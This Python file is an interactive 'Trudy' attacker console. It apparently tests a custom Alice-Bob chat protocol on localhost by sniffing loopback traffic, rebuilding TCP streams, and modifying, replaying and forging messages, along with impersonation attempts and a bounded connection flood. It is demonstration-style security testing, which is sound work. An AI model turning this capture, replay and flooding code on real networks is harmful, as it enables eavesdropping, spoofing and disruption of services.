
import socket
import json
import time
import base64
import threading
import uuid
import struct

from crypto import generate_key_pair, sign
from scapy.all import sniff, IP, IPv6, TCP, Raw


# --------------------------------------------------
# Configuration
# --------------------------------------------------

BUFFER_SIZE = 4096
SOCKET_TIMEOUT = 3

MAX_FLOOD_CONNECTIONS = 20
FLOOD_INTERVAL = 0.25
MAX_FLOOD_DURATION = 5

LOOPBACK_INTERFACE = r"\Device\NPF_Loopback"
MAX_CAPTURE_PACKETS = 10000

server_host = "127.0.0.1"
server_port = 9009

alice_host = "127.0.0.1"
alice_port = 9010

capture_packets = []
capture_lock = threading.Lock()

capture_thread = None
capture_stop_event = threading.Event()

flood_thread = None
flood_stop = threading.Event()

selected_connection = None
captured_messages = []


# --------------------------------------------------
# Basic networking
# --------------------------------------------------

def make_connection(host, port):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(SOCKET_TIMEOUT)
    sock.connect((host, port))
    return sock


def send_raw(sock, message):
    data = json.dumps(message).encode("utf-8") + b"\n"
    sock.sendall(data)
    print("[+] Test message sent")


def send_raw_bytes(host, port, data):
    """
    Attempts to send captured bytes using a NEW TCP connection.

    This is not injection into an existing TCP stream. It will only
    succeed if something is listening at the destination endpoint.
    """
    try:
        with socket.create_connection(
            (host, port),
            timeout=SOCKET_TIMEOUT
        ) as sock:
            sock.sendall(data)

        print(f"[+] Bytes sent to {host}:{port} over a new TCP connection.")
        print("[!] This does not mean they entered the original chat session.")

    except OSError as error:
        print(f"[!] Forwarding attempt failed: {type(error).__name__}: {error}")
        print("[*] The captured endpoint may not be listening for new connections.")


def receive_raw(sock):
    data = b""

    while b"\n" not in data:
        chunk = sock.recv(BUFFER_SIZE)

        if not chunk:
            break

        data += chunk

    if not data:
        return None

    line = data.split(b"\n", 1)[0]

    try:
        return json.loads(line.decode("utf-8"))
    except (json.JSONDecodeError, UnicodeDecodeError):
        return None


def make_request(message_type, **fields):
    return {
        "type": message_type,
        "timestamp": time.time(),
        **fields
    }


# --------------------------------------------------
# Attack: unauthenticated server request
# --------------------------------------------------

def attack_unauthenticated():
    print("[*] Attempting server request without authentication...")

    try:
        sock = make_connection(server_host, server_port)

        send_raw(sock, make_request(
            "USER_DISCOVERY_REQUEST",
            request_id=str(uuid.uuid4())
        ))

        response = receive_raw(sock)

        if response:
            print("[+] Server responded:")
            print(json.dumps(response, indent=4))
        else:
            print("[+] Server closed the connection without a response.")

        sock.close()

    except OSError as error:
        print(f"[!] Connection failed: {error}")


# --------------------------------------------------
# Attack: impersonation attempt
# --------------------------------------------------

def attack_impersonate(username):
    print(f"[*] Attempting to authenticate as {username}...")

    private_key, public_key = generate_key_pair()

    try:
        sock = make_connection(server_host, server_port)
        request_id = str(uuid.uuid4())

        send_raw(sock, make_request(
            "AUTH_REQUEST",
            username=username,
            request_id=request_id
        ))

        challenge = receive_raw(sock)

        if not challenge:
            print("[+] Server did not issue an authentication challenge.")
            sock.close()
            return

        if challenge.get("type") != "AUTH_CHALLENGE":
            print("[+] Authentication was rejected:")
            print(challenge)
            sock.close()
            return

        print("[*] Server issued a fresh authentication challenge.")

        challenge_data = {
            "nonce": challenge["nonce"],
            "username": username,
            "request_id": request_id
        }

        signature = sign(private_key, challenge_data)

        send_raw(sock, make_request(
            "AUTH_RESPONSE",
            request_id=request_id,
            signature=base64.b64encode(signature).decode("ascii")
        ))

        result = receive_raw(sock)

        if result:
            print("[+] Authentication result:")
            print(json.dumps(result, indent=4))
        else:
            print("[!] No authentication result received.")

        sock.close()

    except OSError as error:
        print(f"[!] Impersonation attempt failed: {error}")


# --------------------------------------------------
# Attack: fabricated protected message
# --------------------------------------------------

def attack_forge():
    if alice_port is None:
        print("[!] Alice's endpoint has not been configured.")
        return

    print("[*] Sending a fabricated protected message to Alice's old endpoint...")

    fabricated_message = {
        "type": "PROTECTED_MESSAGE",
        "sequence": 0,
        "session_id": str(uuid.uuid4()),
        "ciphertext": base64.b64encode(
            b"This is a fabricated message from Trudy."
        ).decode("ascii"),
        "mac": base64.b64encode(b"invalid-mac").decode("ascii")
    }

    try:
        sock = make_connection(alice_host, alice_port)
        send_raw(sock, fabricated_message)
        print("[+] Fabricated envelope sent.")
        print("[*] Check Alice's logs for rejection.")
        sock.close()

    except OSError as error:
        print(f"[+] Alice's old endpoint did not accept the connection: {error}")


# --------------------------------------------------
# Attack: bounded connection pressure
# --------------------------------------------------

def flood_worker():
    print(f"[*] Targeting {alice_host}:{alice_port}")
    print("[*] Starting bounded connection-pressure test...")

    start_time = time.time()
    attempts = 0

    while not flood_stop.is_set():
        if time.time() - start_time >= MAX_FLOOD_DURATION:
            break

        if attempts >= MAX_FLOOD_CONNECTIONS:
            break

        try:
            sock = make_connection(alice_host, alice_port)
            print(f"[+] TCP connection established: {sock.getsockname()}")

            send_raw(sock, {
                "type": "INVALID_TEST_MESSAGE",
                "timestamp": time.time()
            })

            sock.close()

        except OSError as error:
            print(f"[DEBUG] Connection failed: {type(error).__name__}: {error}")

        attempts += 1
        time.sleep(FLOOD_INTERVAL)

    print(f"[+] Connection-pressure test finished ({attempts} attempts).")


def start_flood():
    global flood_thread

    if alice_port is None:
        print("[!] Alice's endpoint has not been configured.")
        return

    if flood_thread is not None and flood_thread.is_alive():
        print("[!] A test is already running.")
        return

    flood_stop.clear()
    flood_thread = threading.Thread(target=flood_worker, daemon=True)
    flood_thread.start()


def stop_flood():
    flood_stop.set()
    print("[*] Stopping connection-pressure test...")


# --------------------------------------------------
# Endpoint testing
# --------------------------------------------------

def test_old_endpoint():
    if alice_port is None:
        print("[!] Alice's endpoint has not been configured.")
        return

    print(f"[*] Testing Alice's original endpoint: {alice_host}:{alice_port}")

    try:
        sock = make_connection(alice_host, alice_port)
        print("[!] TCP connection succeeded.")
        print("[*] This does not prove the endpoint still accepts the conversation.")
        sock.close()

    except OSError:
        print("[+] Original endpoint is no longer reachable.")


def show_endpoint():
    print(f"Server: {server_host}:{server_port}")

    if alice_port is None:
        print("Alice's original endpoint: Not configured")
    else:
        print(f"Alice's original endpoint: {alice_host}:{alice_port}")

    print("[*] Trudy does not have access to Alice's replacement endpoint.")


# --------------------------------------------------
# Connection identification
# --------------------------------------------------

def endpoint_key(ip, port):
    return (ip, int(port))


def canonical_connection(source, destination):
    """
    Produces a direction-independent identifier for a TCP connection.
    """
    endpoints = sorted([source, destination])
    return tuple(endpoints)


def packet_connection(packet):
    if packet.haslayer(IP):
        source_ip = packet[IP].src
        destination_ip = packet[IP].dst
    elif packet.haslayer(IPv6):
        source_ip = packet[IPv6].src
        destination_ip = packet[IPv6].dst
    else:
        return None

    tcp = packet[TCP]

    source = endpoint_key(source_ip, tcp.sport)
    destination = endpoint_key(destination_ip, tcp.dport)

    return canonical_connection(source, destination), source, destination


def get_connections():
    with capture_lock:
        packets = list(capture_packets)

    connections = {}

    for packet in packets:
        key = packet["connection"]

        if key not in connections:
            connections[key] = {
                "first_seen": packet["timestamp"],
                "packet_count": 0,
                "payload_bytes": 0
            }

        connections[key]["packet_count"] += 1
        connections[key]["payload_bytes"] += len(packet["payload"])

    return sorted(
        connections.items(),
        key=lambda item: item[1]["first_seen"]
    )


def show_connections():
    connections = get_connections()

    if not connections:
        print("[!] No TCP connections observed yet.")
        print("[*] Start capture and generate some chat traffic.")
        return

    print(f"\n[*] Discovered {len(connections)} TCP connections")

    for index, (key, details) in enumerate(connections):
        first, second = key

        print(f"\n--- Connection {index} ---")
        print(f"Endpoint A: {first[0]}:{first[1]}")
        print(f"Endpoint B: {second[0]}:{second[1]}")
        print(f"First observed: {details['first_seen']}")
        print(f"Packets: {details['packet_count']}")
        print(f"Payload bytes: {details['payload_bytes']}")

    if selected_connection is not None:
        print("\n[*] A connection is currently selected.")


def select_connection(index):
    global selected_connection, captured_messages

    connections = get_connections()

    if index < 0 or index >= len(connections):
        print("[!] Invalid connection index.")
        return

    selected_connection = connections[index][0]
    captured_messages = []

    first, second = selected_connection

    print("[+] Selected connection:")
    print(f"    {first[0]}:{first[1]} <-> {second[0]}:{second[1]}")
    print("[*] Use /messages to extract its application messages.")


# --------------------------------------------------
# Packet capture
# --------------------------------------------------

def capture_packet(packet):
    if not packet.haslayer(TCP):
        return

    tcp = packet[TCP]
    result = packet_connection(packet)

    if result is None:
        return

    connection, source, destination = result

    payload = bytes(packet[Raw].load) if packet.haslayer(Raw) else b""

    entry = {
        "timestamp": float(packet.time),
        "connection": connection,
        "source": source,
        "destination": destination,
        "sequence": int(tcp.seq),
        "acknowledgment": int(tcp.ack),
        "flags": str(tcp.flags),
        "payload": payload,
        "payload_length": len(payload)
    }

    with capture_lock:
        capture_packets.append(entry)

        if len(capture_packets) > MAX_CAPTURE_PACKETS:
            capture_packets.pop(0)


def capture_worker():
    print(f"[*] Capturing TCP traffic on {LOOPBACK_INTERFACE}")
    print("[*] Connection discovery is enabled.")

    try:
        while not capture_stop_event.is_set():
            sniff(
                iface=LOOPBACK_INTERFACE,
                filter="tcp",
                prn=capture_packet,
                store=False,
                timeout=1
            )

    except Exception as error:
        print(f"[!] Capture error: {type(error).__name__}: {error}")

    print("[*] Capture worker stopped.")


def start_capture():
    global capture_thread, selected_connection, captured_messages

    if capture_thread is not None and capture_thread.is_alive():
        print("[!] Packet capture is already running.")
        return

    capture_stop_event.clear()

    with capture_lock:
        capture_packets.clear()

    selected_connection = None
    captured_messages = []

    capture_thread = threading.Thread(
        target=capture_worker,
        daemon=True
    )

    capture_thread.start()
    print("[+] Packet capture started.")


def stop_capture():
    if capture_thread is None or not capture_thread.is_alive():
        print("[!] No active capture.")
        return

    capture_stop_event.set()
    capture_thread.join(timeout=3)

    if capture_thread.is_alive():
        print("[!] Capture thread has not stopped yet.")
    else:
        print("[+] Packet capture stopped.")


# --------------------------------------------------
# TCP stream reconstruction
# --------------------------------------------------

def reconstruct_direction(packets):
    """
    Reassembles payload chunks in TCP sequence order.

    Handles ordinary retransmissions and overlapping chunks.
    A gap in the captured stream is reported; this is a best-effort
    reconstruction, not a full TCP implementation.
    """
    packets = sorted(packets, key=lambda item: item["sequence"])

    if not packets:
        return b"", []

    stream = bytearray()
    metadata = []
    next_sequence = None
    gaps = []

    for packet in packets:
        payload = packet["payload"]

        if not payload:
            continue

        sequence = packet["sequence"]

        if next_sequence is None:
            next_sequence = sequence

        if sequence > next_sequence:
            gaps.append({
                "expected_sequence": next_sequence,
                "next_sequence": sequence
            })

            # Do not invent missing bytes.
            next_sequence = sequence

        if sequence < next_sequence:
            overlap = next_sequence - sequence

            if overlap >= len(payload):
                continue

            payload = payload[overlap:]
            sequence = next_sequence

        if not payload:
            continue

        stream.extend(payload)
        next_sequence = sequence + len(payload)
        metadata.append(packet)

    return bytes(stream), gaps


def parse_json_messages(stream, direction_packets, gaps):
    messages = []

    # Only complete newline-delimited records are treated as messages.
    segments = stream.split(b"\n")

    for segment in segments[:-1]:
        raw = segment + b"\n"

        if not segment:
            continue

        try:
            parsed = json.loads(segment.decode("utf-8"))
            parse_error = None

        except (json.JSONDecodeError, UnicodeDecodeError) as error:
            parsed = None
            parse_error = str(error)

        if direction_packets:
            first_packet = direction_packets[0]
            last_packet = direction_packets[-1]

            source = first_packet["source"]
            destination = first_packet["destination"]

            sequence_start = first_packet["sequence"]
            sequence_end = last_packet["sequence"] + last_packet["payload_length"]

            first_timestamp = first_packet["timestamp"]
            last_timestamp = last_packet["timestamp"]

        else:
            source = None
            destination = None
            sequence_start = None
            sequence_end = None
            first_timestamp = None
            last_timestamp = None

        messages.append({
            "raw": raw,
            "parsed": parsed,
            "parse_error": parse_error,
            "source": source,
            "destination": destination,
            "first_timestamp": first_timestamp,
            "last_timestamp": last_timestamp,
            "sequence_start": sequence_start,
            "sequence_end": sequence_end,
            "gaps": list(gaps)
        })

    return messages


def extract_messages():
    global captured_messages

    if selected_connection is None:
        print("[!] Select a connection first with /select <index>.")
        return

    with capture_lock:
        packets = [
            packet.copy()
            for packet in capture_packets
            if packet["connection"] == selected_connection
        ]

    if not packets:
        print("[!] No packets captured for the selected connection.")
        return

    directions = {}

    for packet in packets:
        direction = (packet["source"], packet["destination"])
        directions.setdefault(direction, []).append(packet)

    messages = []

    for direction, direction_packets in directions.items():
        stream, gaps = reconstruct_direction(direction_packets)

        direction_messages = parse_json_messages(
            stream,
            direction_packets,
            gaps
        )

        messages.extend(direction_messages)

    messages.sort(
        key=lambda message: (
            message["first_timestamp"]
            if message["first_timestamp"] is not None
            else 0
        )
    )

    captured_messages = messages

    print(f"[+] Extracted {len(captured_messages)} complete newline-delimited messages.")

    if not captured_messages:
        print("[!] No complete messages found.")
        print("[*] The capture may have started in the middle of a message.")
        print("[*] Generate more chat traffic and run /messages again.")


# --------------------------------------------------
# Message listing and inspection
# --------------------------------------------------

def show_messages():
    if selected_connection is None:
        print("[!] Select a connection first with /select <index>.")
        return

    extract_messages()

    if not captured_messages:
        return

    print("\n--- Captured Messages ---")

    for index, message in enumerate(captured_messages):
        source = message["source"]
        destination = message["destination"]

        print(f"\nMessage {index}")

        if source and destination:
            print(f"  {source[0]}:{source[1]} -> {destination[0]}:{destination[1]}")

        print(f"  Size: {len(message['raw'])} bytes")

        if message["parsed"] is not None:
            print(f"  Type: {message['parsed'].get('type', 'Unknown')}")
        else:
            print("  Type: Unparsed data")


def get_message(index):
    if index < 0 or index >= len(captured_messages):
        print("[!] Invalid message index.")
        return None

    return captured_messages[index]


def read_message(index):
    message = get_message(index)

    if message is None:
        return

    print(f"\n{'=' * 60}")
    print(f"CAPTURED MESSAGE {index}")
    print(f"{'=' * 60}")

    print("\n--- Direction ---")

    source = message["source"]
    destination = message["destination"]

    if source and destination:
        print(f"Source:      {source[0]}:{source[1]}")
        print(f"Destination: {destination[0]}:{destination[1]}")
    else:
        print("Endpoint information unavailable.")

    print("\n--- Capture Metadata ---")
    print(f"First packet timestamp: {message['first_timestamp']}")
    print(f"Last packet timestamp:  {message['last_timestamp']}")
    print(f"TCP sequence start:     {message['sequence_start']}")
    print(f"TCP sequence end:       {message['sequence_end']}")
    print(f"Message size:           {len(message['raw'])} bytes")

    print("\n--- Stream Reconstruction ---")

    if message["gaps"]:
        print("[!] Sequence gaps were observed:")
        print(json.dumps(message["gaps"], indent=4))
    else:
        print("[+] No sequence gaps detected in the reconstructed stream.")

    print("\n--- Parsed JSON ---")

    if message["parsed"] is not None:
        print(json.dumps(message["parsed"], indent=4))
    else:
        print("[!] This message could not be parsed as JSON.")
        print(f"Parse error: {message['parse_error']}")

    print("\n--- Raw Bytes ---")
    print(repr(message["raw"]))

    print("\n--- Hexadecimal ---")
    print(message["raw"].hex(" "))

    print(f"\n{'=' * 60}")


# --------------------------------------------------
# Message modification
# --------------------------------------------------

def modify_capture(index):
    message = get_message(index)

    if message is None:
        return

    if message["parsed"] is None:
        print("[!] Cannot modify this message as JSON.")
        return

    if not isinstance(message["parsed"], dict):
        print("[!] The captured JSON value is not an object.")
        return

    modified = dict(message["parsed"])

    print("\n--- Original Message ---")
    print(json.dumps(modified, indent=4))

    field = input("\nTop-level field to modify: ").strip()

    if not field:
        print("[!] No field selected.")
        return

    if field not in modified:
        print("[!] That field does not exist.")
        print(f"Available fields: {', '.join(modified.keys())}")
        return

    print(f"Current value: {json.dumps(modified[field])}")
    new_value = input("New value (enter valid JSON): ").strip()

    try:
        modified[field] = json.loads(new_value)

    except json.JSONDecodeError:
        print("[!] Invalid JSON value. Modification cancelled.")
        return

    modified_bytes = json.dumps(
        modified,
        separators=(",", ":")
    ).encode("utf-8") + b"\n"

    print("\n--- Modified Message ---")
    print(json.dumps(modified, indent=4))

    print("\n[!] This is a modified copy. The original capture remains unchanged.")

    confirmation = input(
        "Attempt to send this modified message to the captured destination? (y/n): "
    ).strip().lower()

    if confirmation != "y":
        print("[*] Modification retained only for inspection.")
        return

    destination = message["destination"]

    if destination is None:
        print("[!] Destination endpoint is unavailable.")
        return

    send_raw_bytes(destination[0], destination[1], modified_bytes)


# --------------------------------------------------
# Message replay
# --------------------------------------------------

def replay_capture(index):
    message = get_message(index)

    if message is None:
        return

    destination = message["destination"]

    if destination is None:
        print("[!] Destination endpoint is unavailable.")
        return

    print(f"[*] Original message {index}:")
    print(f"[*] Size: {len(message['raw'])} bytes")
    print(f"[*] Destination: {destination[0]}:{destination[1]}")

    confirmation = input(
        "Attempt to send the exact captured bytes to this destination? (y/n): "
    ).strip().lower()

    if confirmation != "y":
        print("[*] Replay cancelled.")
        return

    # Send the exact original bytes, including the original newline.
    send_raw_bytes(
        destination[0],
        destination[1],
        message["raw"]
    )


# --------------------------------------------------
# Command interface
# --------------------------------------------------

def show_help():
    print("""
Trudy - Network Security Demonstration Attacker

Server attacks:
  /unauth                 Send a request without authenticating
  /impersonate <user>     Attempt to authenticate as another user

Packet capture:
  /capture                Begin capturing TCP traffic
  /stopcapture            Stop packet capture
  /connections            List discovered TCP connections
  /select <index>         Select a connection
  /messages               Extract and list its complete messages
  /read <index>           Display every available detail about a message

Message attacks:
  /modify <index>         Modify a captured JSON message and attempt to send it
  /replay <index>         Attempt to resend an original captured message
  /forge                  Send a fabricated protected envelope

Endpoint attacks:
  /endpoint               Display known endpoints
  /discover               Test whether Alice's old endpoint is reachable
  /flood                  Start bounded connection-pressure test
  /stopflood              Stop connection-pressure test

Other:
  /status                 Display Trudy's configuration
  /help                   Display this help
  /quit                   Exit Trudy

Message workflow:
  /capture
  /connections
  /select 0
  /messages
  /read 0
  /modify 0
  /replay 0

Note:
  Modification and replay currently use a NEW TCP connection.
  They do not inject bytes into an existing Alice-Bob TCP stream.
""")


def show_status():
    print("\n--- Trudy Status ---")
    show_endpoint()

    if capture_thread is not None and capture_thread.is_alive():
        print("Packet capture: Running")
    else:
        print("Packet capture: Stopped")

    if flood_thread is not None and flood_thread.is_alive():
        print("Connection-pressure test: Running")
    else:
        print("Connection-pressure test: Stopped")

    print(f"Captured packets: {len(capture_packets)}")
    print(f"Selected connection: {selected_connection}")
    print(f"Captured messages: {len(captured_messages)}")
    print("--------------------")


def command_loop():
    while True:
        try:
            command = input("\nTrudy> ").strip()

        except (EOFError, KeyboardInterrupt):
            print()
            break

        if not command:
            continue

        parts = command.split()
        action = parts[0].lower()

        if action == "/help":
            show_help()

        elif action == "/unauth":
            attack_unauthenticated()

        elif action == "/impersonate":
            if len(parts) < 2:
                print("Usage: /impersonate <username>")
            else:
                attack_impersonate(parts[1])

        elif action == "/capture":
            start_capture()

        elif action == "/stopcapture":
            stop_capture()

        elif action == "/connections":
            show_connections()

        elif action == "/select":
            if len(parts) < 2 or not parts[1].isdigit():
                print("Usage: /select <connection_index>")
            else:
                select_connection(int(parts[1]))

        elif action == "/messages":
            show_messages()

        elif action == "/read":
            if len(parts) < 2 or not parts[1].isdigit():
                print("Usage: /read <message_index>")
            else:
                read_message(int(parts[1]))

        elif action == "/modify":
            if len(parts) < 2 or not parts[1].isdigit():
                print("Usage: /modify <message_index>")
            else:
                modify_capture(int(parts[1]))

        elif action == "/replay":
            if len(parts) < 2 or not parts[1].isdigit():
                print("Usage: /replay <message_index>")
            else:
                replay_capture(int(parts[1]))

        elif action == "/forge":
            attack_forge()

        elif action == "/flood":
            start_flood()

        elif action == "/stopflood":
            stop_flood()

        elif action == "/endpoint":
            show_endpoint()

        elif action == "/discover":
            test_old_endpoint()

        elif action == "/status":
            show_status()

        elif action == "/quit":
            stop_flood()
            stop_capture()
            print("[*] Trudy shutting down.")
            break

        else:
            print("[!] Unknown command. Use /help.")


# --------------------------------------------------
# Startup
# --------------------------------------------------

def main():
    global server_host, server_port
    global alice_host, alice_port

    print("================================")
    print("       TRUDY ATTACK CONSOLE")
    print("================================")

    server_host = input("Server host [127.0.0.1]: ").strip() or "127.0.0.1"

    port_input = input("Server port [9009]: ").strip()
    server_port = int(port_input) if port_input else 9009

    alice_host = input("Alice's original host [127.0.0.1]: ").strip() or "127.0.0.1"

    alice_port_input = input("Alice's original peer port: ").strip()
    alice_port = int(alice_port_input) if alice_port_input else 9010

    print("\n[*] Trudy is ready.")
    show_help()

    command_loop()


if __name__ == "__main__":
    main()
